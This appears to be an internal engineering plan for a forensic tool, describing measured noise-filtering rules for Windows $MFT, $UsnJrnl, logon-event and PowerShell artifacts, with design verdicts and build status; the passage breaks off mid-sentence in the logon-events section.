# Plan — system-noise filtering for the metadata artifacts

**Status:** Windows is DONE through step 18 (§§3-7). Linux round one is BUILT and real-host VERIFIED
(§8) — 18,540 → 11,570 facts (−37.6%), survival gate passed. Linux round two is PLANNED, not built
(§9) — 11 steps, column-intelligence and one classification rule rather than volume reduction; total
fact count is unchanged, visible falls by 162 (11,459 → 11,297). macOS has not started.
**Read first:** `CLAUDE.md` §"The Forensic Relevance Standard" (§2, §2a, §2b, §2c), then this file.
**Running a new OS pass?** `docs/NOISE-REDUCTION-PLAYBOOK.md` is the procedure — who plans, who
builds, and the rules each Windows round cost a round to learn.
**Sibling:** `docs/PLAN-MALWARE-DETECTION-PIPELINE.md` — a **separate pipeline with a separate
exclusion list**. See §0.

## 0. Two pipelines, two lists, no sharing

| | This document | The malware pipeline |
|---|---|---|
| Question | "Does this record reflect what a **person** did?" | "Is this file malicious?" |
| Operates on | Metadata records — many have no file bytes at all | Files with readable content |
| Mechanism | Path scope, filename/type rules, aggregation | magic bytes → KFF hash → YARA |
| Cost | Milliseconds (Live-safe) | Minutes to hours (Lab-only) |
| Exclusion list | **This one** | **A different one** |

Never merge the lists. A file excluded here as boring is still fully checked there for malware.

## 1. Why KFF cannot solve this — the numbers

Measured on the real Windows 11 host, `full-forensic-sweep-20260903T001118Z`:

- **`NTFS $MFT (Deleted)`: 417 of 798 records (52%) have NO resolved path**, and many have no
  recoverable bytes at all. Nothing to hash → KFF is structurally silent on them.
- **Event Logs / journald**: not files. A logon record has no bytes. KFF cannot apply, ever.
- **`$UsnJrnl` inflation** (97,410 → 24,502 by merging): the *same* file's own change history
  duplicated. Hashing does not merge records.
- **`\Program Files\WindowsApps`**: 29,420 of 46,770 Timeline rows. Individually hashable, but
  reaching "this is noise" via KFF means hashing 29,420 files to compute what the free path scope
  already concluded with zero bytes read.
- **Browser cache / `.tmp` / `store.db-journal`**: dynamically generated, unique per machine. NSRL
  has no canonical hash for *your* cache. KFF returns "no match", not "known-good".

## 2. CORRECTION — reject the "scope deleted files to $Recycle.Bin + Users\*" proposal

This was suggested and **it is actively harmful. Do not implement it.** Measured on the real host:

| | Count |
|---|---:|
| `$MFT (Deleted)` total | 798 |
| in `$Recycle.Bin` | **0** |
| under `Users\` | 112 |
| **UNLOCATED (no resolvable path)** | **417 (52%)** |

Two independent reasons it fails:

1. **`$Recycle.Bin` yields zero.** That tier is `RecycleTrashCollector`'s job. The `$MFT` deleted
   walk exists precisely to find what **bypassed** the recycle bin — shift-delete, emptied bin,
   anti-forensic wiping. Scoping to the bin targets the one case this module is not for.
2. **It would drop the 417 unlocated records — the most forensically interesting ones.** A path
   fails to resolve when the parent directory is *also* deleted and its record reused. That is the
   signature of `rm -rf`/recursive-delete of a whole folder — exactly the act an investigator most
   wants to see. `MftDeletedCollector` already documents this: an unlocated record is KEPT, because
   dropping it "would turn a path-resolution failure into missing evidence."

**Filter by WHAT a record is (name/type/identity), never by whether its path resolved.** That is
already the `ServicingArtifactFilter` philosophy and it survives cross-examination; a
path-availability filter does not.

## 3. Windows — the measured remaining noise

`NTFS $MFT (Deleted)`, 798 rows, **370 (46%) carry a noise-shaped extension**:

| Ext | Count | Ext | Count |
|---|---:|---|---:|
| `.dll` | 111 | `.xml` | 69 |
| `(none)` | 108 | `.dat` | 42 |
| `.tmp` | 84 | `.metadata` | 73 |
| `.png` | 77 | `.pckgdep` | 15 |

`File Activity Timeline`, 17,320 rows: `.dll` 864, `.js` 916, `.json` 923, `.png` 888, `.svg` 694,
`.xml` 519, `.tmp` 212, `.pak` 269, `.log1`/`.log2` 181 each.

Where the noisy deleted records live: 203 unlocated, 78 `Users\Priyanshu\AppData`, 65
`ProgramData\Microsoft\Windows`, plus `Windows\Temp\APPX.*.tmp` staging.

**The operator's decision (2026-09-04):** exclude framework/library/asset files from these modules
even when they belong to user-installed software. Rationale: the *application's presence* is already
reported by `Installed Applications` — the module whose job that is. A deleted-files view should show
**documents and user artifacts**, not the 111 framework DLLs an app shipped with. Same judgement the
Linux pass reached about distro-shipped library packages: report the application, not its payload.

**Candidate rule shape** (verify against real rows before locking):
- Hard-exclude by extension in these modules: `.dll` `.pdb` `.winmd` `.pckgdep` `.metadata`
  `.rslc` `.regtrans-ms` `.log1` `.log2` `.pak` `.pri` `.mui` `.cdf-ms`, plus `.js`/`.css`/`.svg`
  **only under an application package root**, never under a user document folder.
- `.tmp`: exclude when the name matches a machine-generated shape (`APPX.*`, `~16-hex`, `$dpx$`) —
  **not** wholesale; a user's mid-save document is legitimately `.tmp`.
- `.xml`/`.json`/`.png`: exclude only under vendor/app roots, never under `Users\*\{Desktop,
  Documents,Downloads,Pictures}`. A user's `.png` is evidence; an app's icon asset is not.

**Note `.rslc` was reported by the operator but does not appear in the measured scan** — confirm it
against real output before adding.

## 4. Evaluated proposals — verdicts

| Proposal | Verdict |
|---|---|
| Parent MFT ancestry path resolution | **Already built** — `MftDeletedCollector.ResolveDirectory` + `WindowsRawVolumeReader.ResolveDirectory`, with cycle/depth bounds. It is *why* 381 of 798 have paths. Nothing to build. |
| Reason-mask / operation-boundary merging (`$UsnJrnl`) | **Already built** — `UsnJrnlCollector.Consolidate`, merged at the journal's own `USN_REASON_CLOSE`, 97,410 → 24,502, `record_count` carried. |
| Event aggregation / sessionization | **Already built** — Logon Events merged on Windows' own Logon ID (9,896 → 4,085); auditd on `(timestamp, serial)`; sudo PAM triplet on pid. |
| Targeted artifact scoping | **Already built** — `NtfsCollectionScope`, `HighValueHashTargets`, `DocumentRoots`, Gateway #24 §7. |
| Behavioural scoring / anomaly prioritisation | **Already built** — the analyzer layer (`NoiseClassifier`, `OsArtifactRiskAnalyzer`). Not a new technique. |
| **GUID / machine-generated naming heuristics** | **BUILD.** Partly present (`ServicingArtifactFilter`'s component-identity regex) but not applied to GUID-shaped names, `~16-hex.tmp`, or package tokens across the timeline/deleted walks. Cheap, name-only, no I/O. |
| **SID / principal filtering** | **BUILD, carefully.** Only `WindowsOsMetricsCollector` decodes `S-1-5-18/19/20` today. Filtering machine-account/service-principal events is sound — but a service *installed by an attacker* also runs as SYSTEM, so this must be **classify-and-hide** (§2a), never hard-exclude. |
| **Logon-type scoping** | **BUILD as classify, not exclude.** Type 2 (interactive) / 10 (RDP) are human; type 5 (service) is the OS. Confirmed standard DFIR practice. But type 3 (network) can be lateral movement and type 5 can be attacker persistence — hide by default, never drop. |
| **Directory churn / burst-rate filtering** | **BUILD — with a hard caveat.** Collapsing 50+ writes in 5s into a summary row is real, but a mass *deletion* burst is `rm -rf`, which is evidence. Collapse must preserve the file list and the count, and must never apply to delete-reason records. |
| **Digital signature verification (Authenticode)** | **BUILD — highest-value new signal.** Confirmed in X-Ways/EnCase. Needs **no database**: the trust chain is embedded in the PE (or a catalog). Independent of both magic bytes and KFF. Same limitation: needs readable bytes, so silent on overwritten deleted records. |
| **Frequency stacking / LFO** | **BUILD LATER, analyzer layer only.** Real (SANS FOR508) but classically needs a fleet or a clean baseline to compare against; ForenSight is single-target, so rarity can only be computed *within* one host's dataset. Can only ever be a **flag**, never a filter — rare proves neither evidence nor noise. |
| **Process tree & lineage normalisation** | **BUILD (operator requested).** Real technique. Scoped to *execution* artifacts (Process Snapshot, Prefetch/Amcache chains), not the `$MFT`/journal families this document otherwise covers. |
| **Temporal windowing & activity clustering** | **BUILD (operator requested).** Note this is a **report/UI** feature, not a collection-time filter — it changes how a human browses legitimate rows, and reduces nothing in `facts.json`. Owner: `report-frontend`. |

## 5. Build order — STATUS

All seven steps are BUILT and verified in one combined real-host sweep on the Windows 11 VM,
`vm-results/windows/verify/full-forensic-sweep-20260905T215708Z` (2026-09-05). **63,886 facts on the
2026-09-03 baseline sweep → 29,304 on the same machine after steps 1-7.**

| Step | Where | Measured on the real host |
|---|---|---|
| 1. Extension/name rules | `MetadataNoiseRules` | `$UsnJrnl` 31,568 → 2,990 rows; `File Activity Timeline` 17,320 → 10,142 |
| 2. GUID / machine-generated names | `MetadataNoiseRules` | folded into the above |
| 3. Logon type + principal | `WindowsPrincipals`, `EventLogsCollector`, `NoiseClassifier` | 3,314 logon rows, **598 classified `service-principal`**; every one of the 2,716 human-account rows stays visible |
| 4. Burst/churn collapse | `UsnJrnlCollector.CollapseBursts` | 6 folder bursts absorbing 159 operations *after* steps 1-2 had already removed the framework churn; deletes and renames never collapsed |
| 5. Authenticode verification | `PersistenceCollector` | signature + masquerading indicator on every autostart binary |
| 6. Process lineage / temporal clustering | `ProcessLineage`, `facts-table.js` | 146 of 146 live processes carry a resolved chain; the table draws an activity break after an hour of silence |
| 7. Frequency stacking | `FrequencyStacker` | 2,154 execution rows stacked — 1,036 named by ONE artifact, 1,118 corroborated by two or more |

**Step 3 rejected the obvious rule.** Hiding by logon TYPE (2/10 human, 3/5 machine) is standard DFIR
advice and it is wrong here: on this host all 1,076 type-3 (network) rows were the human user's own
SSH sessions, and every type-5 row already had an OS-created target account. The test is the
PRINCIPAL, and the type rides along in the reason text.

**Step 7 also rejected its own obvious rule.** True LFO flags the rare; measured, 291 of 487 distinct
executables appeared exactly once, so a rarity flag fires on 60% of them and means nothing without a
fleet baseline. It stacks CORROBORATION instead — which artifacts name this binary — and stays a
flag, never a filter.

### Original build order

1. **Windows extension/name rules** (§3) — biggest measured win, cheapest, no I/O. Verify on the
   real host that user documents survive.
2. **GUID / machine-generated name heuristics** — extends `ServicingArtifactFilter`.
3. **Logon-type + SID classification** — as `noise_class` stamps, hidden not dropped.
4. **Burst/churn collapse** — deletes excluded from collapsing.
5. **Authenticode verification** — new signal, file-content side.
6. **Process tree normalisation**, then **temporal clustering** (report-side).
7. Frequency stacking last, analyzer-only.

Every step: real-host verify per `CLAUDE.md`'s gate, count and disclose every dropped fact in the
footprint, one module per commit with the measured before/after in the message.

---

## 6. Windows volume, part two — steps 8–11

**Designed 2026-09-06. BUILT and verified the same day.** Steps 1–7 cut the sweep from 63,886 facts
to 29,304, but they hit the deleted-file walk hardest. Four tables carried ~70% of what remained, and
none of them had had its own per-artifact reasoning yet (§2b). The composition table below is
measured on `full-forensic-sweep-20260905T215708Z` (kept as
`vm-results/windows/baseline-20260905T215708Z`); the result is measured on
`vm-results/windows/verify/full-forensic-sweep-20260905T225315Z`, the same machine.

**29,304 facts → 26,087, and the rows an examiner actually reads went 22,376 → 9,924 (−56%).**

| Step | Where | Measured on the real host |
|---|---|---|
| 8a. App-state HARD-EXCLUDE | `NtfsCollectionScope.VendorPayloadTrees` | 0 metadata-walk rows remain under `winevt`, `sru`, `USOPrivate` or either service account's `AppData`; the `\ServiceProfiles` NTUSER hives above them stay in scope (29 rows) |
| 8b. App-state CLASSIFY-AND-HIDE | `noise-rules.json` + the new `NoiseRule.Sub` | `system-churn` 938 → 7,456. Timeline visible rows 9,830 → 1,982; `$UsnJrnl` 2,408 → 1,724 |
| 9. Directory records | `NoiseClassifier.DirectoryRecordNoiseReason` | 4,002 of 4,097 folder rows hidden; 95 of the 98 folders inside a user profile stay visible (the 3 hidden are the `AppData` folder records themselves) |
| 10. Logon repetition stacking | `EventLogsCollector.StackRepeatedLogons` | 3,314 → 1,066 rows. 124 stacks absorbed 2,356 rows; the largest holds 556 logons and carries all 556 timestamps |
| 11a. Script-block reassembly | `EventLogsCollector.ConsolidateScriptBlocks` | 866 fragment records → 204 rows carrying 102 distinct scripts. Deepest reassembly 50 fragments / 533,660 characters; 2 wrapped scripts flagged with `fragments_missing`. All 44 `4688` rows untouched |
| 11b. Classic-channel lifecycle | `NoiseClassifier.EngineLifecycleNoiseReason` | 1,087 event-400 rows hidden; all 9 event-800 rows (which carry what ran) stay visible |

**What had to survive, and did.** All 48 `File Activity Timeline` user-document paths are present and
visible — byte-identical set to the baseline, nothing lost and nothing hidden, including the seeded
`Users\Priyanshu\Documents\counterparty-agreement.docx` and `kyc-pack\payout-ledger.xlsx`. All 80
`$UsnJrnl` Desktop operations visible. All 102 distinct `ScriptBlockId`s present. Zero failed logons
stacked (the host has none to stack, so the constraint is proven by test, not by this sweep).

### Three deviations from the design, all narrower on purpose

**Step 10 yields 124 stacks, not "2,716 → ~30".** The estimate counted the two dominant shapes and
ignored the tail. Keyed honestly on (events, target account name AND SID, logon type, source process,
workstation, IP) the host carries 124 repeated shapes; four of them hold 2,218 rows between them and
the rest are small. A looser key would have merged acts that are not the same act, which is the one
thing §2c forbids.

**Step 11's second half hides less than "delegate the classic channel".** Only the engine/provider
LIFECYCLE ids (400/403/600) are classified — records that say a PowerShell session existed and carry
no command at all (measured: no parsed EventData beyond an opaque blob). Event 800 carries what ran
and is untouched, as is every 4103/4104. This needs no cross-channel overlap proof, which the design
itself said to establish before dropping anything.

**`NoiseRule` gained an optional `sub` field.** The app-state globs
(`AppData/Local/{Packages,Microsoft,Google}`) had to be scoped to the two metadata walks: those same
directories hold the Edge and Chrome profiles, PSReadLine's console history and the Recent/LNK store.
Unscoped, the rules would have hidden the browser and shell-history modules' own findings — the
modules whose entire job is that data. A rule with no `sub` behaves exactly as before.

### Found while verifying, NOT caused by this work — the event-log tiers duplicate each other

`full-forensic-sweep` runs `windows.eventlogs` AND `windows.eventlogs.lab`, and each emits the same
facts: 533 + 533 `Logon Events`, 124 + 124 `Process Execution`. Present identically in the
2026-09-05 baseline (1,657 + 1,657 and 440 + 440), so it predates steps 8–11 — but it doubles every
event-log row in the report and is the "one artifact = one module" rule being broken by a template.
Fix belongs with the template/registry, not here.

### What is left in the four big tables — the composition steps 8-11 were designed against

### What is actually left in the four big tables

| Artifact | Rows | Composition |
|---|---:|---|
| `File Activity Timeline` | 10,142 | **7,035 AppData** — 2,883 `Local\Packages` (UWP app state), 2,460 `Local\Microsoft`, 358 `Local\Google`, 690 under `Windows\ServiceProfiles\*\AppData`. **4,217 are directory records.** In Desktop/Documents/Downloads/Pictures: **227** |
| `Logon Events` | 3,314 | 598 already hidden (step 3). Of the 2,716 visible, **2,152 are two shapes repeated 1,076 times each**: sshd 4648 + 4624, same account, same process |
| `NTFS $UsnJrnl` | 2,990 | 1,341 AppData, 566 unlocated, 183 `Windows\System32\winevt`, 73 `sru`, 50 USO update store, **80 on the Desktop** |
| `Process Execution` | 880 | **836 are 4104 PowerShell script blocks — only 101 distinct `ScriptBlockId`s.** One script is split across up to 50 events |
| `Event Record` | 1,089 | 100% the classic `Windows PowerShell` channel — the same activity as the 4104 rows, in a second format |

### Step 8 — application-state path rules for the two metadata walks

Applies to `File Activity Timeline` and `NTFS $UsnJrnl`. The §2a dividing question decides the
mechanism per path, and it splits them:

- **HARD-EXCLUDE** — `Windows\ServiceProfiles\{LocalService,NetworkService}\AppData\**`,
  `Windows\System32\winevt\**`, `Windows\System32\sru\**`, `ProgramData\USOPrivate\UpdateStore\**`.
  These are the OS's own service accounts and its own logging/telemetry stores. No person has a way
  to put anything there through normal use, and the machine writes them constantly.
- **CLASSIFY-AND-HIDE** — `Users\*\AppData\Local\Packages\*\{LocalCache,LocalState,Settings,AC}\**`,
  `Users\*\AppData\Local\Microsoft\**`, `Users\*\AppData\Local\Google\**`. A suspect CAN drop a file
  in their own AppData, so dropping it at collection is indefensible; hiding it is not.

Never touches `Users\*\{Desktop,Documents,Downloads,Pictures,Videos,Music}` — the 227 rows that are
the actual point of the table. ~6,700 timeline + ~1,400 journal rows move behind the toggle or out.

### Step 9 — directory records in the timeline

4,217 of 10,142 timeline rows describe a FOLDER, not a file. A directory's timestamps move whenever
anything inside it changes, so the row restates what its children already say.

**CLASSIFY-AND-HIDE, with one carve-out that matters:** a folder directly under a user's own roots is
kept visible, because the folder NAME is evidence in its own right — an emptied folder with an
incriminating name is exactly the row an examiner needs, and it has no children left to speak for it.

### Step 10 — repetition stacking for `Logon Events`

The same §2c rule as step 4's folder bursts, keyed on repetition instead of a folder: collapse rows
sharing (event id, target account, logon type, source process, workstation/IP) into one row carrying
`occurrence_count`, first/last time, and every absorbed timestamp. 2,716 visible rows → ~30.

**Constraints, same shape as step 4's:** never stack a FAILED logon (4625) — ten failures then a
success is the brute-force signature, and stacking would erase it; never stack across accounts or
across logon types; keep every timestamp so the cadence survives.

### Step 11 — reassemble PowerShell script blocks, then delegate the duplicate channel

Not noise reduction — an evidence fix that happens to reduce volume. 4104 events carry
`ScriptBlockId`, `MessageNumber` and `MessageTotal`: Windows splits one script across up to 50
events, and the report currently shows 836 fragments no one can read. Merge on `ScriptBlockId`,
order by `MessageNumber`, concatenate into one `script_text`, and carry `record_count` plus the
fragment count. 880 → ~145 rows, each a complete script.

Then delegate the classic `Windows PowerShell` channel (1,089 rows) to the 4104 set where they
describe the same activity — the same call the Linux pass made when it skipped `auth.log` in favour
of journald. Verify the overlap on the real host before dropping anything; a classic-channel record
with no 4104 sibling stays.

### Verification — DONE

One combined `full-forensic-sweep --lab` on the Windows VM per `CLAUDE.md`'s gate, 2026-09-06 →
`vm-results/windows/verify/full-forensic-sweep-20260905T225315Z`. Every survival check above passed;
the numbers are in the status table at the top of this section.

Two corrections to what this section originally asked for, both because the design's figures were
counted loosely:

- **"the 227 user-document timeline rows"** — the timeline carries **48** distinct paths under
  Desktop/Documents/Downloads/Pictures, not 227, and the check that matters is that the set is
  IDENTICAL before and after. It is: 48 → 48, nothing lost, nothing hidden.
- **"every 4625 failed logon"** — this host has **zero**. The constraint is real and is proven by
  `EventVolumeAndAppStateNoiseTests.Failed_logons_are_never_stacked`, not by this sweep. Do not read
  the sweep as evidence for it.

**Result: 29,304 → 26,087 facts; 22,376 → 9,924 visible rows.** The projection of ~12–13k *facts*
conflated facts with visible rows — steps 8b, 9 and 11b classify rather than drop, by design, so the
fact count falls only by what 8a excludes and 10/11a merge. `Document Content` (2,936) is
deliberately out of scope here — it belongs to Phase 4 of `docs/MODULE-INTELLIGENCE-PASS.md`.

---

## 7. Windows volume, part three — steps 12–18

**Designed 2026-09-06. Step 12 is BUILT; steps 13-18 are not.** Steps 8–11 took visible rows from 22,376 to 9,924. This
section measures what is *still* visible in the ten highest-volume tables on the same real host —
`vm-results/windows/verify/full-forensic-sweep-20260905T225315Z/facts.json` (26,087 facts), compared
against `vm-results/windows/baseline-20260905T215708Z/facts.json` where noted. Every count below is a
`python3` pass over that exact file, not an estimate. `Document Content` and `PII Hit` are out of
scope — someone else owns those.

Current visible/hidden split, measured:

| Artifact | Total | Visible | Hidden |
|---|---:|---:|---:|
| File Activity Timeline | 9,626 | 1,982 | 7,644 |
| NTFS `$MFT` (Deleted) | 4,496 | 27 | 4,469 |
| NTFS `$UsnJrnl` | 3,185 | 1,724 | 1,461 |
| Logon Events | 1,066 | 528 | 538 |
| Persistence (Live Snapshot) | 587 | 587 | 0 |
| Shimcache | 442 | 427 | 15 |
| Amcache | 415 | 410 | 5 |
| Prefetch | 358 | 358 | 0 |
| Scheduled Tasks | 238 | 238 | 0 |
| Log Integrity | 188 | 188 | 0 |

**Correction to the brief this section was scoped against.** `NTFS $MFT (Deleted)` was flagged as
"NOT yet touched by any of steps 1–11, likely the biggest remaining win." Measured, that is wrong: a
*sibling* mechanism — `UserDeletionScope` (`src/ForenSight.Modules/common/UserDeletionScope.cs`,
operator decision 2026-09-05, predates this plan's step numbering but ships in the same binary) —
already carries it from 4,496 to 27 visible. It is not the biggest remaining win; §7.4 below measures
the small, real gap left in it instead. Stating this plainly matches this document's own habit (§6
did the same to two of its own targets) — a plan that cannot correct its own scoping is not
trustworthy about anyone else's numbers either.

### 7.1 (A) NTFS `$UsnJrnl` — 1,724 visible

**Composition, measured** (`Fields.path`, grouped by prefix; a null path is UNLOCATED):

| Bucket | Rows |
|---|---:|
| UNLOCATED | 1,013 |
| `Windows\Prefetch` | 261 |
| `Users\...\AppData\Roaming\Microsoft` | 95 |
| `forensight\*` (this VM's own dev/test tree — see note below) | 86 |
| `ProgramData` | 80 |
| `Users\...\Desktop` | 80 |
| `Windows\System32` | 66 |
| `Windows\appcompat` | 22 |
| `Users\...\NTUSER.DAT` | 11 |
| `Users\...\AppData\LocalLow\Microsoft` | 8 |

The 1,013 UNLOCATED rows, broken down by name (§2 forbids filtering on path resolution, so this has
to be a name judgement):

- **360 of 375 unlocated `.xml` files are `CompDB[...].xml`** — `DesktopTargetCompDB_ar-sa.xml`,
  `DesktopTargetCompDB_bg-bg.xml`, one per shipped locale. `MetadataNoiseRules.ComponentDatabaseCab`
  (`src/ForenSight.Modules/common/MetadataNoiseRules.cs:133`) already recognizes this exact token for
  `.cab` — `CompDB[^\\/]*\.cab$` — but Windows Update ships the SAME component-database payload as
  `.xml` too, and the regex's `\.cab$` anchor misses it. This is a **gap in an already-approved
  hard-exclude**, not a new category.
- **325 of the 342 unlocated, extension-less names are a closed set of 13 strings — `cs`, `da`,
  `de`, `es`, `fr`, `it`, `ja`, `ko`, `nl`, `pl`, `pt`, `ru`, `tr` — each appearing exactly 25 times.**
  These are Windows Update's per-language resource folders, the bare (non-regional) form of the same
  convention `MetadataNoiseRules.LanguageTagName` already matches when it carries a hyphenated region
  (`zh-TW`). `^[a-z]{2,3}(-[a-z0-9]{2,8}){1,3}$` requires the hyphen; a bare `de` never matches.
- 34 `.exe`: **17 `createdump.exe` + 17 `forensight.exe`, always paired** (a 1:1 correlation — see §7.6
  defect 1). `forensight.exe` is this tool's own CLI binary; `createdump.exe` is the generic .NET
  crash-dump helper any managed process leaves behind when it dies. Only the first is safe to name —
  see below.
- Residual, not proposed for a rule (too small, too specific to this run): `LocalFoDEnum` (4),
  `HistoryCix` (2), `Metadata` (1), a bare numeric pair (1). ~$8 rows, left alone.

**Mechanism, per bucket:**

- **CompDB `.xml` and the bare language codes: HARD-EXCLUDE.** Not a new category — both extend a
  mechanism CLAUDE.md's own Forensic Relevance Standard already accepted for the hyphenated/`.cab`
  forms: a name Windows Update itself generates by a fixed convention, checked before any path exists
  to reason about. No suspect chooses a folder named `de` as a Windows Update artifact; a suspect
  *naming their own folder* `de` is indistinguishable from this at the UNLOCATED tier regardless — the
  same tradeoff `LanguageTagName` already accepted for `zh-TW`. Reuses
  `MetadataNoiseRules.ComponentDatabaseCab`/`LanguageTagName` — one regex edit and one new small regex
  respectively, not a new mechanism.
- **`forensight.exe`: HARD-EXCLUDE**, by extending `ServicingArtifactFilter.IsOwnArtifact`
  (`src/ForenSight.Modules/common/ServicingArtifactFilter.cs:63`) to also match this tool's own binary
  name. This is portable, not a VM-specific patch: **any** real deployment leaves USN churn on its own
  extracted/executed `forensight.exe`, so a customer's real case gets the same self-contamination this VM
  shows. `createdump.exe` is NOT touched — it is generic .NET crash evidence that could point at any
  managed process, including a malicious one, on a real target.
- **`Windows\Prefetch` (261), `Windows\System32\Tasks` (21 of the System32 66), `Windows\appcompat`
  (22): CLASSIFY-AND-HIDE.** These are journal churn of the exact files the dedicated Prefetch,
  Scheduled Tasks and Amcache collectors already parse properly (run count, last-run times, trigger,
  exec command, signature status) — the journal row adds only "this file's own bytes changed," which
  is redundant with what the artifact that owns this data reports. Suspect-reachable (an attacker can
  touch any of these three), so classify, never drop.
- **`Roaming\Microsoft\Windows\CloudStore` (95, one path, one file inside it hit 95 times):
  CLASSIFY-AND-HIDE.** Windows' Content Delivery Manager/Start-menu-suggestion cache, rewriting itself
  in the background. New sub-scoped `noise-rules.json` entry, `"sub": "NTFS $UsnJrnl"` only — the
  sibling `Roaming\Microsoft\Windows\Recent` (21 rows) and `Start Menu` (23) in the SAME parent
  directory are real shell-activity artifacts and must not be touched; scoping by the full path
  including `CloudStore` keeps them out of reach of this rule automatically.
- **`ProgramData\Microsoft\Search` (29) and `ProgramData\Microsoft\EdgeUpdate` (11):
  CLASSIFY-AND-HIDE.** Background indexer and browser auto-updater churn. `ProgramData\Microsoft\
  Windows Defender` (34, folded into the 80) is deliberately NOT touched — `NtfsCollectionScope`
  already carves out `\Scans`/`\Support` on the stated ground that "a Defender detection is evidence,"
  and this section has no new information that overrides that.
- **`Windows\System32\config` (45) and `Users\...\NTUSER.DAT` (11): NO CHANGE.** Registry hive
  writes are exactly the persistence surface `NtfsCollectionScope`'s own comment names them as. Left
  visible on purpose.
- **`forensight\*` (86 rows): NOT a rule target.** This is ForenSight's own build/test tree on the
  *dev* VM — `forensight\bin`, `forensight\out\*`, `forensight\seed.ps1`. Per the standing "VM is not
  the target spec" rule, no real customer target will ever have a `forensight\` directory unless the
  investigator's own toolkit sits there; building a rule around it would be overfitting to this one
  VM. Left alone, disclosed here as VM noise, not proposed for any mechanism.

**What must survive, verified:** all 80 Desktop `$UsnJrnl` operations (untouched — none of the new
rules glob `\Desktop\`); the 11 NTUSER.DAT writes; every `Windows\System32\config` hive write; the 4
Windows Defender `\Scans`/`\Support` rows.

**Before/after:** 1,724 → 583 visible (removing 360 CompDB-`.xml` + 325 bare-language-code +
17 `forensight.exe` at collection, and classifying 95 CloudStore + 304 Prefetch/Tasks/appcompat + 40
Search/EdgeUpdate behind the toggle).

### 7.2 (B) File Activity Timeline — 1,982 visible

Timeline resolves a path for essentially every allocated record (0 UNLOCATED among the 1,982 — every
allocated file has a live parent), so this table's problem is entirely about resolved paths, not
names on their own.

**Composition:**

| Bucket | Rows |
|---|---:|
| `Windows` (Prefetch 364, System32\Tasks 233, System32\config 39, INF n/a¹, appcompat 8, other 25) | 868 |
| `Program Files (x86)` | 330 |
| `ProgramData` | 175 |
| `forensight\*` (VM-only, not a rule target — same reasoning as §7.1) | 145 |
| `Users\...\AppData\Roaming\Microsoft` | 118 |
| `Program Files` | 40 |
| `Users\...\Documents` / `Downloads` / `Desktop` | 28 / 14 / 13 |
| `Users\...\AppData\LocalLow\Microsoft` | 28 |
| `Users\Default\...` | 40 |
| `$WinREAgent` | 8 |
| `System Volume Information` | 4 |

¹ `Windows\INF` carries 169 rows — deliberately excluded from every proposal below.
`NtfsCollectionScope`'s own comment names it explicitly: "USB device first-insert" evidence. Left
alone.

**`Program Files (x86)`, by extension (330 rows):** `.data` 123, `.exe` 82, `(none)` 60, `.dat` 15,
`.sig` 13, `.psm1` 5, `.bat` 5, `.sccd` 4, `.wav` 4, `.table` 4, `.bin` 4, `.pb` 3, `.mof` 2, `.ttf` 2.
`.data`/`.dat`/`.sig`/`.sccd`/`.table`/`.pb`/`.mof`/`.ttf`/`.wav` (170 rows) are vendor
signature-database/config-blob shapes (this VM's is an AV/VMware payload; the shape generalizes). NOT
proposed: `.exe`, `.bat`, `.psm1` — `MetadataNoiseRules`'s own comment says it plainly for `.ps1`
("a script is exactly what an investigator wants"), and `Program Files` is a documented real-world
persistence target for an attacker running elevated. `(none)` (60 rows) is left as an unexamined
residual — mixed, no single safe pattern found.

**`Windows\System32\Tasks` (233) — the SAME redundancy as §7.1's 21, at Timeline's larger scale.**
Every one of these is a raw task-XML file the dedicated Scheduled Tasks collector already parses into
name/trigger/exec/signature. `Windows\Prefetch` (364) and `Windows\appcompat` (8) are the same story.

**`Users\Default\...` (40 rows, Timeline only — 0 in `$UsnJrnl`, 0 in `$MFT` (Deleted)).** This is
the OS's **profile template** — copied to stamp out a new account, never logged into by a person.
CLASSIFY-AND-HIDE, not hard-exclude: "Default Profile hijacking" (planting a payload in
`C:\Users\Default` so every future account inherits it) is a documented technique, so a suspect
*can* have put something here — this is exactly the §2a line, decided the safe way rather than the
fast way.

**`$WinREAgent` (8) and `System Volume Information` (4, Timeline only): HARD-EXCLUDE**, extending
`NtfsCollectionScope.VendorPayloadTrees` (`src/ForenSight.Modules/common/NtfsCollectionScope.cs:55`)
with two more entries. Both are ACL-restricted to SYSTEM, hold no user-reachable surface (Windows
Recovery Environment staging; VSS/System Restore's own bookkeeping), and are the *same* class of
"filesystem talking to itself" the existing `$Extend` entry already covers — this is closing a gap in
an existing rule, not adding a new philosophical category. Note `System Volume Information` is
**already** hard-dropped for `$MFT` (Deleted) via `UserDeletionScope.SystemTrees` — this brings
Timeline/`$UsnJrnl` into line with what that sibling mechanism already assumed.

**`ProgramData\Microsoft\Search` (24): CLASSIFY-AND-HIDE**, same rule as §7.1's 29.

**Mechanism summary and what must survive:** `Program Files (x86)\Microsoft` (real, launchable,
possibly-used software — Edge, OneDrive, Office components — is deliberately NOT touched, the exact
§2b call the Linux pass made about pre-installed-but-usable packages), all 28+14+13 Documents/
Downloads/Desktop rows, `Users\Priyanshu\AppData\Local\qBittorrent` (12, a real installed app's own
data), `Windows Defender\Scans`/`Support`, `Windows\INF`, `Windows\System32\config`.

**Before/after:** 1,982 → 1,131 (170 asset-extension hard-exclude + 12 `$WinREAgent`/SVI hard-exclude,
plus 605 Prefetch/Tasks/appcompat + 40 `Users\Default` + 24 Search classified behind the toggle).

### 7.3 (C) Logon Events — 528 visible

**This is a correctness bug, not a missing noise rule**, and it is this section's single highest-value
finding.

`Logon Events` totals 1,066 = 533 from `windows.eventlogs` + 533 from `windows.eventlogs.lab`, exactly
— the already-disclosed event-log tier duplication from §6 ("Found while verifying, NOT caused by
this work"). Every count below is against that duplicated 1,066/528; fixing the duplication (owned by
the template/registry per §6) will halve these numbers again, independently of this fix.

Of the 528 visible rows, 470 are single (unstacked) and 58 are already-built repetition stacks
(§6 step 10) representing 2,336 individual logons. **508 of the 528 visible rows — 96% — name a
target account matching `sshd_<digits>`**, OpenSSH's own per-connection privilege-separation virtual
account, and every one of them is event **4648** ("a logon was attempted using explicit
credentials") fired by `DESKTOP-69AG4NE$` (the machine account, SID `S-1-5-18`) via
`C:\Windows\System32\OpenSSH\sshd.exe` targeting `localhost`. This is sshd authenticating *itself*
internally for every incoming SSH connection — not a human logging on.

**Why it isn't already classified, when the exact same accounts' 4624/4634 records already are**:
`total sshd_* target rows` across ALL Logon Events = 1,016; of those, 508 are hidden correctly (4624/
4634, which carry `data_TargetUserSid = S-1-5-111-...` — the per-session virtual-account SID prefix
`WindowsPrincipals.ServiceSidPrefixes` already matches) and **508 are visible** — every one of them
